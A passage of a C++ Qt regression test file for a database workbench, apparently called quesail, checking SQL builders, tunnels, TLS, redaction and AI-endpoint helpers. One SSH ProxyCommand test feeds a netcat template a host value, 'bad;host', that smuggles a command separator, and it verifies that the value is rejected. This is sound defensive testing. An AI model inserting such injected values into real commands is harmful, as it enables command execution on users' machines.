    // Group 2: Schema Compare, Data Compare & FK Cross-Schema
    {
        quesail::Cancellation cancel = std::make_shared<std::atomic_bool>(true);
        QVERIFY(quesail::isSchemaCompareCancellationRequested(cancel));
        const auto hunks = quesail::computeDdlLineDiffHunks("a\nb\n", "a\nc\n");
        QVERIFY(hunks.size() >= 3);
        using ColPairs = QVector<QPair<int, int>>;
        QCOMPARE(quesail::mapColumnsByNameForTableCopy({"id", "email", "name"}, {"name", "id"}),
                 ColPairs({{0, 1}, {2, 0}}));
        QCOMPARE(quesail::formatCrossSchemaFkTargetLabel("sales", "billing", "invoices", "id"),
                 QStringLiteral("billing.invoices(id)"));
    }

    // Group 3: PG & MySQL Routines, Partitions & Rollback Timer
    {
        QVERIFY(quesail::buildPostgresRefreshMaterializedViewSql("analytics", "mv_daily", true, true)
                    .contains("REFRESH MATERIALIZED VIEW CONCURRENTLY \"analytics\".\"mv_daily\""));
        QVERIFY(quesail::buildPostgresPartitionsCatalogSql("public", "events").contains("pg_inherits"));
        QVERIFY(quesail::isPostgresUnloggedPersistenceFlag("u"));
        QVERIFY(quesail::buildMysqlPartitionsCatalogSql("app", "events").contains("information_schema.PARTITIONS"));
        QVERIFY(quesail::buildMariaDbDatabaseEventPrivilegeSql("app", "alice", "localhost", true)
                    .contains("GRANT EVENT ON `app`.*"));
        QCOMPARE(quesail::formatStableRollbackTimerLabel(65900), QStringLiteral("01:05"));
    }

    // Group 4: MSSQL, Oracle & OceanBase Oracle
    {
        QVERIFY(quesail::normalizeSqlServerCreateOrAlterProcDdl("CREATE PROCEDURE dbo.p AS SELECT 1;")
                    .startsWith("CREATE OR ALTER PROCEDURE"));
        QCOMPARE(quesail::buildSqlServerSpatialWktSelectExpr("geo", "GEOGRAPHY"),
                 QStringLiteral("[geo].STAsText() AS [geo]"));
        QCOMPARE(quesail::formatSqlServerGeographyWktLiteral("POINT(1 2)", 4326),
                 QStringLiteral("geography::STGeomFromText('POINT(1 2)', 4326)"));
        QVERIFY(quesail::wrapOracleProcedureCallWithSavepoint("BEGIN my_proc; END;").contains("SAVEPOINT quesail_sp_call;"));
        QVERIFY(quesail::buildOracleUniqueConstraintDdl("APP", "USERS", "UQ_EMAIL", {"EMAIL"}, true)
                    .contains("ADD CONSTRAINT \"UQ_EMAIL\" UNIQUE (\"EMAIL\")"));
        QVERIFY(quesail::buildOceanBaseOracleRoutineSearchSql("APP", "ORD_PROC").contains("ALL_OBJECTS"));
        quesail::OceanBaseQueryDiagnosticRecord rec{"tr-42", 18, 250, "SUCCESS"};
        QVERIFY(quesail::formatOceanBaseDiagnosticSummary(rec).contains("trace=tr-42"));
        QCOMPARE(quesail::buildOracleRolePrivilegeDiffSql("ALICE", {"SELECT ANY"}, {"CREATE SESSION"}).size(), 2);
        QVERIFY(quesail::buildOracleBlockingSessionsCatalogSql(false).contains("GV$SESSION"));
    }

    // Group 5: Doris, KingbaseES, Informix & Firebird
    {
        QVERIFY(quesail::buildDorisAlterTableCommentSql("dw", "fact_sales", "Daily facts").contains("MODIFY COMMENT"));
        QCOMPARE(quesail::buildDorisCatalogTablesSql("iceberg_cat", "sales"), QStringLiteral("SHOW TABLES FROM `iceberg_cat`.`sales`;"));
        QCOMPARE(quesail::quoteKingbaseQualifiedObjectName("my-schema", "my-table"), QStringLiteral("\"my-schema\".\"my-table\""));
        QCOMPARE(quesail::formatKingbaseExtendedTypeName("com.kingbase8.util.KBobject"), QStringLiteral("KBOBJECT"));
        QCOMPARE(quesail::classifyInformixObjectFolder("E"), QStringLiteral("External Tables"));
        QVERIFY(quesail::buildFirebirdExecuteBlockWithParamsSql({{"p1", "INTEGER"}}, "SELECT :p1 FROM RDB$DATABASE;").contains("EXECUTE BLOCK (p1 INTEGER = ?)"));
    }

    // Group 6: MongoDB, Redis, Cassandra & Elasticsearch
    {
        const auto insCmd = quesail::buildMongoInsertCommand("users", QJsonArray{QJsonObject{{"name", "Ada"}}}, true);
        QCOMPARE(insCmd.value("insert").toString(), QStringLiteral("users"));
        QVERIFY(quesail::buildMongoArrayFieldUpdateDoc("tags", QJsonArray{QStringLiteral("vip")}, "push").contains("$push"));
        QCOMPARE(quesail::filterAndCollectRedisKeys({"user:1", "order:2", "user:2"}, {"user:*"}),
                 QStringList({QStringLiteral("user:1"), QStringLiteral("user:2")}));
        const auto awsRedis = quesail::detectManagedRedisEndpointProfile("clustercfg.prod.abc.cache.amazonaws.com");
        QVERIFY(awsRedis.clusterMode && awsRedis.tlsRequired);
        const auto azureRedis = quesail::detectManagedRedisEndpointProfile("appcache.redis.cache.windows.net");
        QCOMPARE(azureRedis.defaultPort, 6380);
        const auto esBody = quesail::enableElasticsearchSearchProfiling(QJsonObject{{"size", 10}});
        QVERIFY(esBody.value("profile").toBool());
        QJsonObject esShard;
        esShard.insert("id", "[idx][0]");
        esShard.insert("searches", QJsonArray{QJsonObject{{"rewrite_time", 500000.0},
                                                          {"query", QJsonArray{QJsonObject{{"type", "TermQuery"}, {"time_in_nanos", 2000000.0}}}}}});
        QJsonObject esRoot;
        esRoot.insert("profile", QJsonObject{{"shards", QJsonArray{esShard}}});
        const auto parsedShards = quesail::parseElasticsearchProfileShards(esRoot);
        QCOMPARE(parsedShards.size(), 1);
        QVERIFY(parsedShards.at(0).queryTimeMs >= 1.9);
    }

    // Group 7: Grid Formatting, TLS & Data Dictionary
    {
        QCOMPARE(quesail::formatUtcOffsetLabel(8 * 3600), QStringLiteral("UTC+08:00"));
        QCOMPARE(quesail::formatLazyBlobGridPlaceholder(2048, "image/png"), QStringLiteral("[BLOB 2.0 KB (image/png)]"));
        QCOMPARE(quesail::classifyGridCellNullState(QVariant()), quesail::GridNullClassification::SqlNull);
        QCOMPARE(quesail::classifyGridCellNullState(QStringLiteral("")), quesail::GridNullClassification::EmptyString);
        QCOMPARE(quesail::classifyGridCellNullState(QStringLiteral("NULL")), quesail::GridNullClassification::LiteralNullText);
        QCOMPARE(quesail::formatQueryManagerMetric(12345.0, 0), QStringLiteral("12,345"));
        QVERIFY(quesail::buildPrintableDataDictionaryHtml("app", {{"users", {"id", "email"}}}).contains("@media print"));
    }

    // Group 8: Keymap, Explain Zoom, Theme Contrast & Desktop Settings
    {
        const auto sc = quesail::defaultDialogAndCopyShortcuts(false, "markdown");
        QCOMPARE(sc.value("dialog.apply"), QStringLiteral("Ctrl+Return"));
        QCOMPARE(sc.value("copy.defaultFormat"), QStringLiteral("markdown"));
        QCOMPARE(quesail::computeExplainGraphZoomScale(2.0, 3.0, 0.25, 3.0), 3.0);
        QVERIFY(quesail::hasSufficientChartContrast(QColor(0, 0, 0), QColor(255, 255, 255), 4.5));
        QCOMPARE(quesail::ui::buildQuickSelectAllTableSql(quesail::DatabaseKind::SQLServer, "dbo", "orders", 50),
                 QStringLiteral("SELECT TOP 50 * FROM [dbo].[orders];"));
        QVERIFY(quesail::ui::computeBindVariablesDialogMinHeightPx(20, 4) > 250);
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        ApplicationSettings app;
        app.highContrastThemeMode = true;
        app.enableAiFeatures = false;
        app.defaultCopyFormat = QStringLiteral("json");
        saveApplicationSettings(dir.filePath("s.json"), app);
        const auto reloaded = loadApplicationSettings(dir.filePath("s.json"));
        QVERIFY(reloaded.highContrastThemeMode && !reloaded.enableAiFeatures);
        QCOMPARE(reloaded.defaultCopyFormat, QStringLiteral("json"));
        QCOMPARE(clampReadableUiFontSizePt(5), 9);
    }
}

void WorkbenchRegressionTest::testSprintBSBugFixesAndRegressions() {
    // ERD Crow's Foot 0..n vs 1..n & public schema FK match
    QCOMPARE(quesail::er::resolveFkChildMultiplicity(true, false), quesail::er::CrowsFootMultiplicity::ZeroOrMore);
    QCOMPARE(quesail::er::resolveFkChildMultiplicity(false, false), quesail::er::CrowsFootMultiplicity::OneOrMore);
    QVERIFY(quesail::er::erForeignKeyTargetsTable("", "users", "public", "USERS", "public"));

    // MariaDB CHECK strictly scoped to table + schema
    const QString checkSql = quesail::buildScopedMariaDbCheckConstraintsSql("app", "orders");
    QVERIFY(checkSql.contains("CONSTRAINT_SCHEMA = 'app'") && checkSql.contains("TABLE_NAME = 'orders'"));

    // PG BEGIN ATOMIC, MySQL safe replace & DELIMITER strip, PG read-only CTE
    QVERIFY(quesail::containsPostgresBeginAtomicRoutineBody("CREATE FUNCTION f() RETURNS int BEGIN ATOMIC RETURN 1; END;"));
    QVERIFY(!quesail::isSafeToReplaceMysqlRoutineBody("CREATE PROCEDURE p() SELECT (1;"));
    QCOMPARE(quesail::stripMysqlDelimiterDirectivesForWireExec("DELIMITER //\nCREATE PROCEDURE p() BEGIN SELECT 1; END //\nDELIMITER ;"),
             QStringLiteral("CREATE PROCEDURE p() BEGIN SELECT 1; END ;"));
    QVERIFY(quesail::isReadOnlyPostgresCteQuery("WITH cte AS (SELECT 1) SELECT * FROM cte"));
    QVERIFY(!quesail::isReadOnlyPostgresCteQuery("WITH d AS (DELETE FROM t RETURNING id) SELECT * FROM d"));

    // SQL Server CASE WHEN balanced check & Firebird DECIMAL param preservation
    QVERIFY(quesail::hasBalancedSqlServerCaseBlocks("SELECT CASE WHEN x = 1 THEN 'CASE' ELSE 'END' END -- CASE\nFROM t"));
    QCOMPARE(quesail::formatFirebirdProcedureParamType(16, 2, -2, 12), QStringLiteral("DECIMAL(12, 2)"));

    // Kingbase V8R6 UNION cast & OceanBase DECIMAL scale & DBMS_OUTPUT fallback
    QVERIFY(quesail::buildKingbaseV8R6SchemaObjectsUnionSql("public").contains("::text") &&
            quesail::buildKingbaseV8R6SchemaObjectsUnionSql("public").contains("::boolean"));
    QVERIFY(!quesail::oceanBaseSupportsDbmsOutput("ORA-00904: DBMS_OUTPUT not supported"));
    QVERIFY(!quesail::isOraclePackageBodyEditable("SYS", "CREATE OR REPLACE PACKAGE BODY p AS END;", false));
    QCOMPARE(quesail::formatOceanBaseDecimalPreservingScale("123.450000"), QStringLiteral("123.450000"));
    QVERIFY(quesail::buildOceanBaseDatabaseSizeFallbackSql("app").contains("CDB_OB_TABLET_REPLICAS"));

    // MongoDB insertOne without _id by default & Cassandra canonical UUID
    const QString insOne = quesail::formatMongoDocumentAsInsertOneSnippet(
        "orders", QJsonObject{{"_id", "secret_oid"}, {"total", 10}}, false);
    QVERIFY(insOne.contains("insertOne(") && !insOne.contains("_id"));
    QCOMPARE(quesail::formatCqlUuidCanonicalString(QStringLiteral("0x550E8400E29B41D4A716446655440000")),
             QStringLiteral("550e8400-e29b-41d4-a716-446655440000"));
    QCOMPARE(quesail::normalizeRedisKeySearchPattern("sess:user*"), QStringLiteral("sess:user*"));

    // Timestamp precision, 4 MiB edit ceiling, Pool Key Isolation, TLS Truststore & Redaction
    QCOMPARE(quesail::formatTimestampPreservingPrecision("2026-01-01T12:00:00.12", 6),
             QStringLiteral("2026-01-01 12:00:00.120000"));
    QVERIFY(quesail::isTextCellSafelyEditableWithoutTruncation(512 * 1024));
    QCOMPARE(quesail::formatUtf8JsonValueForInspector(QByteArray("{\"k\":\"中文\"}")).contains("中文"), true);
    QVERIFY(quesail::buildIsolatedConnectionPoolKey("p1", "db", 5432, "u", "app", "fp1") !=
            quesail::buildIsolatedConnectionPoolKey("p2", "db", 5432, "u", "app", "fp2"));
    QVERIFY(!quesail::validateTlsCertificateAndProtocol("verify-ca", "", "TLSv1.2").valid);
    QVERIFY(quesail::validateTlsCertificateAndProtocol("require", "", "TLSv1.0").legacyProtocolWarning);
    const auto redacted = quesail::redactSensitiveFieldsFromJsonObject(
        QJsonObject{{"host", "db"}, {"password", "hunter2"}, {"nested", QJsonObject{{"apiKey", "sk-123"}}}});
    QCOMPARE(redacted.value("password").toString(), QStringLiteral("******"));
    QCOMPARE(redacted.value("nested").toObject().value("apiKey").toString(), QStringLiteral("******"));

    // Shortcuts Ctrl+Enter/Ctrl+F + AltGr reject + AI toggle off
    QVERIFY(quesail::isAllowedCustomActionShortcut("Ctrl+Enter", true, true));
    QVERIFY(quesail::isAllowedCustomActionShortcut("Ctrl+F", true, true));
    QVERIFY(!quesail::isAllowedCustomActionShortcut("Ctrl+Alt+8", true, true));
    QVERIFY(!quesail::ui::shouldDisplayAiUiAffordances(false, true));
}

void WorkbenchRegressionTest::testSprintBTFeatures() {
    // Group 1: SQL Parameters, Script Splitting & Editor Helpers
    {
        const auto params = quesail::extractAllBindParametersForDialog("SELECT * FROM t WHERE id = :id AND org = $1 AND tag = @tag AND x = ?");
        QCOMPARE(params.size(), 4);
        QCOMPARE(quesail::wrapPastedTextToColumnWidth("alpha beta gamma delta epsilon zeta", 12).split('\n').size(), 3);
        QVERIFY(quesail::isClickHouseWithFillReadQuery("SELECT d FROM (SELECT day AS d FROM t ORDER BY day WITH FILL)"));
    }

    // Group 2: DDL & Engine Compatibility
    {
        const QString uqDdl = quesail::appendPostgresUniqueConstraintsToCreateTableDdl(
            "CREATE TABLE \"users\" (\"id\" int, \"email\" text);",
            {{QStringLiteral("uq_users_email"), {QStringLiteral("email")}}});
        QVERIFY(uqDdl.contains("CONSTRAINT \"uq_users_email\" UNIQUE (\"email\")"));
        QCOMPARE(quesail::buildPostgresDropIndexOrConstraintDdl("public", "users", "uq_users_email", true),
                 QStringLiteral("ALTER TABLE \"public\".\"users\" DROP CONSTRAINT \"uq_users_email\";"));
        QVERIFY(quesail::isPgVectorExtensionType("vector(1536)"));
        QVERIFY(quesail::isOracle23cNativeJsonType("JSON"));
        QCOMPARE(quesail::buildOracleJsonColumnDdl("payload", 23), QStringLiteral("\"payload\" JSON"));
        QCOMPARE(quesail::buildOracleJsonColumnDdl("payload", 19, true),
                 QStringLiteral("\"payload\" CLOB CHECK (\"payload\" IS JSON FORMAT JSON STRICT)"));
        QVERIFY(quesail::isClickHouseJsonColumnType("Object('json')"));
        QVERIFY(quesail::clickHouseLowCardinalitySupportsFilterMenu("LowCardinality(String)"));
        QCOMPARE(quesail::buildSqliteReplaceViewStatements("v_active", "SELECT 1").size(), 2);
        QString pathErr;
        QVERIFY(quesail::isValidNewSqliteDatabasePath("/tmp/app.sqlite", &pathErr));
        QCOMPARE(quesail::buildTdengineCloudRestDisplayUrl("cloud.tdengine.net", "iot_db"),
                 QStringLiteral("https://cloud.tdengine.net/rest/sql/iot_db"));
        QCOMPARE(quesail::resolveNacosConfigListApiPath("/nacos", 3), QStringLiteral("/nacos/v3/admin/cs/config/list"));
        QVERIFY(quesail::shouldResetDuckDbConnectionAfterCancel("TransactionContext Error: transaction is aborted"));
        QCOMPARE(quesail::buildSqlServerXmlSafeSelectExpr("doc", "XML"),
                 QStringLiteral("CAST([doc] AS NVARCHAR(MAX)) AS [doc]"));
    }

    // Group 3: Data Edit, Filter, Grid & History
    {
        const auto updates = quesail::buildBulkCellUpdateStatements(
            quesail::DatabaseKind::PostgreSQL, "\"public\".\"items\"",
            {{"\"id\" = 1", "name", "'A'"}, {"\"id\" = 1", "qty", "5"}, {"\"id\" = 2", "name", "'B'"}});
        QCOMPARE(updates.size(), 2);
        QCOMPARE(quesail::resolveEditableRowKeyColumns(quesail::DatabaseKind::PostgreSQL, {"id"}, {}, {"ctid", "name"}),
                 QStringList{QStringLiteral("ctid")});
        QCOMPARE(quesail::buildDateBetweenFilterSql(quesail::DatabaseKind::PostgreSQL, "created_at", "2026-01-01", "2026-01-31", true),
                 QStringLiteral("\"created_at\" BETWEEN '2026-01-01' AND '2026-01-31 23:59:59.999999'"));
        QCOMPARE(quesail::buildCleanFullTextSearchWhereClause("body @@ 'hello'", "status = 'archived'", false),
                 QStringLiteral("body @@ 'hello'"));
        QCOMPARE(quesail::trimRecentFiltersHistory({"a=1", "a=1", "b=2", "c=3"}, 2).size(), 2);
        QCOMPARE(quesail::buildQuotedFetchLimitedSelectSql(quesail::DatabaseKind::PostgreSQL, "my-schema", "my table", 25),
                 QStringLiteral("SELECT * FROM \"my-schema\".\"my table\" LIMIT 25;"));
        QCOMPARE(quesail::formatArrayCellWithLengthBadge({"x", "y", "z"}), QStringLiteral("[3] [x, y, z]"));
        QCOMPARE(quesail::formatConsistentGeometryPreview(QByteArray(), "POINT(10 20)"), QStringLiteral("POINT(10 20)"));
    }

    // Group 4: Export, Import, GeoJSON, MongoDB CSV & Backup
    {
        const auto fc = quesail::exportRowsAsGeoJsonFeatureCollection(
            {"id", "geom"}, {{"1", "POINT(120.5 31.2)"}}, 1);
        QCOMPARE(fc.value("type").toString(), QStringLiteral("FeatureCollection"));
        QCOMPARE(quesail::exportRowsAsJsonArray({"id"}, {{"7"}}).size(), 1);
        QCOMPARE(quesail::formatColumnAsSqlInList({"a", "O'Reilly"}, true), QStringLiteral("('a', 'O''Reilly')"));
        quesail::CopyAsParameters cp{",", '"', "NULL", "\n", true};
        QVERIFY(quesail::formatRowsWithCopyAsParameters({"a", "b"}, {{"1", "hello, world"}}, cp).contains("\"hello, world\""));
        QCOMPARE(quesail::buildSafeOverwriteStagingPath("/tmp/metrics.csv"), QStringLiteral("/tmp/.metrics.csv.quesail.tmp"));
        const auto docs = quesail::parseCsvToMongoDocuments("name,age,active\nAda,30,true\n", true);
        QCOMPARE(docs.size(), 1);
        QCOMPARE(docs.at(0).toObject().value("age").toInt(), 30);
        QVERIFY(docs.at(0).toObject().value("active").toBool());
        QCOMPARE(quesail::normalizeBackupFileExtensions({"SQL", ".dump", "sql"}),
                 QStringList({QStringLiteral(".sql"), QStringLiteral(".dump")}));
        QVERIFY(quesail::validateLocalDumpOutputPath("/tmp/backup.sql"));
        QCOMPARE(quesail::validateCsvImportRowWidths("a,b\n1,2\n3\n").size(), 1);
    }

    // Group 5: SSH, AWS SSM/Profiles & Connection Sorting
    {
        const auto ssmArgs = quesail::buildAwsSsmPortForwardCommandArgs("i-0123", "10.0.0.5", 5432, 15432, "prod", "us-east-1");
        QVERIFY(ssmArgs.contains("AWS-StartPortForwardingSessionToRemoteHost"));
        QCOMPARE(quesail::resolveSshConfigHostnameAlias("Host prod-bastion\n  HostName 10.20.30.40\n", "prod-bastion"),
                 QStringLiteral("10.20.30.40"));
        QCOMPARE(quesail::resolveSshTunnelLocalEndpointHost("localhost", true), QStringLiteral("localhost"));
        QCOMPARE(quesail::resolveSshTunnelLocalEndpointHost("localhost", false), QStringLiteral("127.0.0.1"));
        QVERIFY(quesail::sshPrivateKeyRequiresPassphrasePrompt("-----BEGIN ENCRYPTED PRIVATE KEY-----"));
        QCOMPARE(quesail::resolveEffectiveSshUsername("", "cfguser", "sysuser"), QStringLiteral("cfguser"));
        QCOMPARE(quesail::formatWallixBastionSshUsername("oracle", "db01", "ops"), QStringLiteral("oracle@db01:SSH:ops"));
        const auto cli = quesail::parseCliSshTunnelFlags({"--ssh-host", "jump.internal", "--ssh-port", "2222", "--ssh-pass", "s3cr3t"});
        QCOMPARE(cli.sshHost, QStringLiteral("jump.internal"));
        QCOMPARE(cli.sshPort, 2222);
        QVERIFY(cli.passwordFlagRedacted);
        QVERIFY(quesail::clickHouseRequiresExternalBrowserAuth("ExternalBrowser"));

        quesail::ConnectionProfile p1, p2;
        p1.name = QStringLiteral("Zeta");
        p2.name = QStringLiteral("Alpha");
        const auto sorted = quesail::sortSavedConnectionsByName({p1, p2}, true, false);
        QCOMPARE(sorted.first().name, QStringLiteral("Alpha"));
    }

    // Group 6: Desktop Grid, Tabs & Settings UX
    {
        QCOMPARE(quesail::ui::preserveTableColumnOrderForFilterDialog({"id", "email", "created_at"}, {"created_at", "id"}),
                 QStringList({QStringLiteral("id"), QStringLiteral("created_at")}));
        QCOMPARE(quesail::ui::alignFilterDialogSortArrow(Qt::DescendingOrder), Qt::DescendingOrder);
        QVERIFY(quesail::ui::shouldApplyFilterDialogOnKey(Qt::Key_Return, Qt::NoModifier));
        QCOMPARE(quesail::ui::recommendedFilterDebounceMs(50000), 300);
        const auto pageState = quesail::ui::computeGridPaginationState(250, 2, 100);
        QCOMPARE(pageState.totalPages, 3);
        QCOMPARE(pageState.offset, 100);
        QVERIFY(pageState.hasPrev && pageState.hasNext);
        QVERIFY(quesail::ui::shouldAutoOpenEnumComboOnFocus(true, true));
        QCOMPARE(quesail::ui::parseTabularClipboardTextForNewRows("a\tb\n1\t2\n").size(), 2);
        QVERIFY(quesail::ui::shouldShowTabBarQuickActionButtons(2));
        QCOMPARE(quesail::ui::resolvePasteTargetTabId("detached-tab", "main-tab"), QStringLiteral("detached-tab"));
    }
}

void WorkbenchRegressionTest::testSprintBTBugFixesAndRegressions() {
    // Bind parameters ignore ::cast, strings & comments; Snowflake trailing comments after ';' stripped
    {
        const auto params = quesail::extractAllBindParametersForDialog(
            "SELECT ':ignored'::text, col FROM t -- :commented\nWHERE id = :user_id AND flag := 1 /* :block */");
        QCOMPARE(params.size(), 1);
        QCOMPARE(params.at(0).name, QStringLiteral("user_id"));

        QCOMPARE(quesail::stripTrailingCommentsAfterSemicolon("SELECT 1;\n-- trailing comment"),
                 QStringLiteral("SELECT 1;"));
        QCOMPARE(quesail::splitSqlScriptByBlankLines("SELECT 1;\n\nSELECT 2;").size(), 2);
    }

    // PG vs MySQL DROP FK, PG UNIQUE NULLS NOT DISTINCT, MariaDB <10.2.5 GENERATION_EXPRESSION omit
    {
        QVERIFY(quesail::buildDropForeignKeyDdl(quesail::DatabaseKind::PostgreSQL, "public", "orders", "fk_user")
                    .contains("DROP CONSTRAINT"));
        QVERIFY(quesail::buildPostgresUniqueNullsDistinctClause("uq_code", {"code"}, true)
                    .contains("NULLS NOT DISTINCT"));
        QVERIFY(!quesail::buildMariaDbVersionAwareColumnsCatalogSql("app", "orders", 10, 1, 48)
                     .contains(", GENERATION_EXPRESSION,"));
    }

    // ClickHouse IP leading slash strip, numeric array unquoted, nested array
    {
        QCOMPARE(quesail::stripClickHouseIpLeadingSlash("/10.0.0.1"), QStringLiteral("10.0.0.1"));
        QCOMPARE(quesail::formatClickHouseNumericArrayLiteral({"10", "20", "30"}), QStringLiteral("[10, 20, 30]"));
        QCOMPARE(quesail::formatClickHouseNestedStringArrayDisplay({{"a", "b"}, {"c"}}),
                 QStringLiteral("[['a', 'b'], ['c']]"));
    }

    // Data Edit & Grid: MSSQL BIT literal, locale-independent hex PK, parenthesized filter, NUMERIC(18,0), BIGSERIAL sort, history duration, Redis unicode
    {
        QCOMPARE(quesail::formatSqlServerBitLiteral(true), QStringLiteral("1"));
        QCOMPARE(quesail::formatSqlServerBitLiteral("false"), QStringLiteral("0"));
        QCOMPARE(quesail::formatLocaleIndependentBinaryPkLiteral(quesail::DatabaseKind::Oracle, QByteArray("\x0A\x1B", 2)),
                 QStringLiteral("HEXTORAW('0A1B')"));
        QCOMPARE(quesail::appendParenthesizedResultSetFilter("a = 1 OR b = 2", "c = 3"),
                 QStringLiteral("(a = 1 OR b = 2) AND (c = 3)"));
        QCOMPARE(quesail::formatExactNumericGridValue(QStringLiteral("123456789012345678")),
                 QStringLiteral("123456789012345678"));
        QVERIFY(quesail::compareAdaptiveOrderValues(QStringLiteral("9"), QStringLiteral("10"), QStringLiteral("bigserial")) < 0);

        quesail::QueryHistoryEntry e1, e2;
        e1.id = 1; e1.durationMs = 50;
        e2.id = 2; e2.durationMs = 500;
        QCOMPARE(quesail::sortQueryHistoryByDuration({e1, e2}, true).first().id, 2);
        QCOMPARE(quesail::unescapeJsonUnicodeEscapesToUtf8(QStringLiteral("{\"city\":\"\\u4e0a\\u6d77\"}")),
                 QStringLiteral("{\"city\":\"上海\"}"));
    }

    // XLSX binary hex, strict UTF-8 fallback, AWS profile names without secrets, verify-full SSL, >5 schema rules, preference "whitespace" -> "Grid"
    {
        QCOMPARE(quesail::formatBinaryCellForXlsxExport(QByteArray("\xDE\xAD", 2)), QStringLiteral("0xDEAD"));
        bool fallback = false;
        QCOMPARE(quesail::decodeSpreadsheetImportTextSafely("\xEF\xBB\xBF中文", &fallback), QStringLiteral("中文"));
        QVERIFY(!fallback);

        const QString awsIni = "[default]\naws_access_key_id = AKIAEXAMPLE\n[profile analytics-ro]\nregion = us-west-2\n";
        QCOMPARE(quesail::parseAwsCredentialsProfileNames(awsIni),
                 QStringList({QStringLiteral("default"), QStringLiteral("analytics-ro")}));
        QVERIFY(quesail::expandSshProxyCommandTokens("nc -X connect %h %p", "bad;host", 22).isEmpty());
        QCOMPARE(quesail::expandSshProxyCommandTokens("nc -X connect %h %p", "db.internal", 22),
                 QStringList({QStringLiteral("nc"), QStringLiteral("-X"), QStringLiteral("connect"),
                              QStringLiteral("db.internal"), QStringLiteral("22")}));
        QCOMPARE(quesail::normalizeServerImportSslMode("verify-full"), QStringLiteral("verify-full"));

        QStringList rules;
        for (int i = 0; i < 8; ++i)
            rules = quesail::addSchemaIncludeFilterRule(rules, QStringLiteral("schema_%1").arg(i));
        QCOMPARE(rules.size(), 8);

        const auto hits = filterPreferenceEntries(buildBuiltinPreferenceSearchCatalog(), QStringLiteral("whitespace"));
        QVERIFY(!hits.isEmpty());
        QCOMPARE(hits.first().section, QStringLiteral("Grid"));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        ApplicationSettings s;
        s.jsonViewerWordWrap = false;
        s.compactDataGridHeader = true;
        saveApplicationSettings(dir.filePath("prefs.json"), s);
        const auto reloaded = loadApplicationSettings(dir.filePath("prefs.json"));
        QVERIFY(!reloaded.jsonViewerWordWrap && reloaded.compactDataGridHeader);
    }
}

void WorkbenchRegressionTest::testSprintBUFeatures() {
    // Group 1: AI Profiles (Ollama, Azure OpenAI, Responses API, Text-to-SQL)
    {
        QCOMPARE(quesail::normalizeOllamaOrCompatibleChatUrl("localhost:11434"),
                 QStringLiteral("http://localhost:11434/v1/chat/completions"));
        QCOMPARE(quesail::buildAzureOpenAiChatCompletionsUrl("https://myorg.openai.azure.com", "gpt4o-dep"),
                 QStringLiteral("https://myorg.openai.azure.com/openai/deployments/gpt4o-dep/chat/completions?api-version=2024-06-01"));
        const auto respReq = quesail::buildOpenAiResponsesApiRequest("gpt-5", "list users", "Be concise");
        QCOMPARE(respReq.value("model").toString(), QStringLiteral("gpt-5"));
        const QString prompt = quesail::buildTextToSqlPromptEnvelope(quesail::DatabaseKind::PostgreSQL, {"users(id, email)"}, "top 5");
        QVERIFY(prompt.contains("users(id, email)") && prompt.contains("top 5"));
        QVERIFY(quesail::diagnoseAiEndpointHttpError(404, "http://localhost:11434/chat", "not found").contains("404"));
    }

    // Group 2: MCP Server Tools & Scope
    {
        const auto schema = quesail::ensureMcpToolDefinitionCompatibility(QJsonObject{{"name", "query"}}, true);
        QCOMPARE(schema.value("resultType").toString(), QStringLiteral("json"));
        QVERIFY(schema.contains("inputSchema"));
        const auto env = quesail::buildMcpToolStructuredEnvelope("list_tables", QJsonArray{QStringLiteral("users")}, false);
        QCOMPARE(env.value("structuredContent").toObject().value("tool").toString(), QStringLiteral("list_tables"));
        QCOMPARE(quesail::clampMcpQueryMaxRows(0, 200, 5000), 200);
        QCOMPARE(quesail::clampMcpQueryMaxRows(99999, 200, 5000), 5000);
        QCOMPARE(quesail::resolveMcpTargetConnectionId("Analytics DB", {{"id-1", "Main DB"}, {"id-2", "Analytics DB"}}),
                 QStringLiteral("id-2"));
    }

    // Group 3: DDL, Indexes & Multi-Engine Compatibility
    {
        QCOMPARE(quesail::buildSqlServerAlterColumnDdl("dbo", "users", "bio", "NVARCHAR(500)", true),
                 QStringLiteral("ALTER TABLE [dbo].[users] ALTER COLUMN [bio] NVARCHAR(500) NULL;"));
        QVERIFY(quesail::buildCompositeIndexCreateDdl(quesail::DatabaseKind::PostgreSQL, "public", "events",
                                                      "ix_events_tags", {"tags"}, false, "gin").contains("USING gin"));
        QCOMPARE(quesail::extractSqliteCheckConstraintsFromDdl("CREATE TABLE t(age INT, CHECK (age >= 0), CHECK (age < 150));").size(), 2);
        QVERIFY(quesail::buildTableIndexSizesCatalogSql(quesail::DatabaseKind::PostgreSQL, "public", "orders").contains("pg_relation_size"));
        QVERIFY(quesail::buildObjectCommentDdl(quesail::DatabaseKind::PostgreSQL, "TABLE", "public", "orders", "Orders")
                    .contains("COMMENT ON TABLE \"public\".\"orders\" IS 'Orders';"));
        QCOMPARE(quesail::qualifySqlServerIndexTargetTable("", "orders"), QStringLiteral("[dbo].[orders]"));
        QCOMPARE(quesail::applyDuckDbDefaultDataViewLimit("SELECT * FROM events;", 500),
                 QStringLiteral("SELECT * FROM events LIMIT 500;"));
        QCOMPARE(quesail::buildFirebirdAlterColumnTypeDdl("orders", "note", "VARCHAR(512)"),
                 QStringLiteral("ALTER TABLE \"orders\" ALTER COLUMN \"note\" TYPE VARCHAR(512);"));
        QCOMPARE(quesail::buildMysqlAccountLockDdl("temp_user", "localhost", true),
                 QStringLiteral("ALTER USER 'temp_user'@'localhost' ACCOUNT LOCK;"));
    }

    // Group 4: Connection URLs, Cloud SQL, Kerberos, Join Builder, Dependencies & Monitor
    {
        const auto gss = quesail::buildPostgresKerberosGssOptions("require", "postgres");
        QCOMPARE(gss.size(), 2);
        QCOMPARE(quesail::buildVisualJoinClauseSql(quesail::DatabaseKind::SQLServer, "INNER", "[dbo].[orders]", "o", "o.uid = u.id", "HASH"),
                 QStringLiteral("INNER HASH JOIN [dbo].[orders] o ON o.uid = u.id"));
        QCOMPARE(quesail::formatHumanReadableDependencyKind("S0"), QStringLiteral("Sequence"));
        QCOMPARE(quesail::formatHumanReadableDependencyKind("y"), QStringLiteral("Synonym"));
        QCOMPARE(quesail::formatRunningQueryElapsedTime(450), QStringLiteral("450 ms"));
        QCOMPARE(quesail::formatRunningQueryElapsedTime(3665000), QStringLiteral("1h 01m 05s"));
        QVERIFY(quesail::buildSafeSessionProcessListSql(quesail::DatabaseKind::PostgreSQL).contains("pg_stat_activity"));
        quesail::Cancellation cancel = std::make_shared<std::atomic_bool>(true);
